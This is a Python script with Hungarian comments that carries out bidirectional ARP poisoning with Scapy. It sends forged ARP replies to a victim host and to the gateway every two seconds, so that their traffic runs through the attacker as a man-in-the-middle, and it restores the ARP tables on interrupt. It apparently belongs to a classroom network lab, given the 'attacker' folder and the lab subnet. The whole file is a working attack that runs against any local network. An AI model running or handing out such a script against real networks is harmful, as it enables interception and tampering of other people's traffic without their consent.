#!/usr/bin/env python3
r"""Kétirányú ARP poisoning: az áldozat és a gateway felé is azt hazudjuk,
hogy a másik MAC-címe a miénk. Így a kétirányú forgalom rajtunk át megy (MITM).

Futtatás (Linux/macOS): sudo python arp_spoof.py eth0 <PC-V-IP> 172.16.10.1
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\arp_spoof.py "Ethernet" <PC-V-IP> 172.16.10.1

A <PC-V-IP> értékét a PC-V-n olvasd le (Linux: ip addr show, Windows: ipconfig);
a DHCP-pool miatt a PC-V címe nem garantáltan .20.
"""
import sys, time
from scapy.all import ARP, send, arping, conf

from _common import pick_iface, ensure_utf8_stdout, ensure_privileges


def get_mac(ip, iface):
    ans, _ = arping(ip, iface=iface, verbose=0)
    if not ans:
        raise ValueError(f"Nem sikerült feloldani a(z) {ip} MAC-címét — "
                         f"ellenőrizd az interfészt és a VLAN-t.")
    return ans[0][1].src


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    victim = sys.argv[2] if len(sys.argv) > 2 else None
    gateway = sys.argv[3] if len(sys.argv) > 3 else None
    if not victim or not gateway:
        print("[HIBA] Hiányzó az áldozat vagy a gateway IP-címe. "
              "Használat: python arp_spoof.py <iface> <victim_ip> <gateway_ip>",
              file=sys.stderr)
        sys.exit(1)
    conf.iface = iface
    try:
        vmac, gmac = get_mac(victim, iface), get_mac(gateway, iface)
    except ValueError as e:
        print(f"[HIBA] {e}", file=sys.stderr)
        sys.exit(1)
    print(f"[*] áldozat {victim} @ {vmac} | gw {gateway} @ {gmac}")
    try:
        while True:
            send(ARP(op=2, pdst=victim, psrc=gateway, hwdst=vmac), verbose=0, iface=iface)
            send(ARP(op=2, pdst=gateway, psrc=victim, hwdst=gmac), verbose=0, iface=iface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("[*] Takarítás: eredeti ARP-k visszaállítása...")
        send(ARP(op=2, pdst=victim, psrc=gateway, hwdst=vmac, hwsrc=gmac),
             count=3, verbose=0, iface=iface)
        send(ARP(op=2, pdst=gateway, psrc=victim, hwdst=gmac, hwsrc=vmac),
             count=3, verbose=0, iface=iface)


if __name__ == "__main__":
    main()
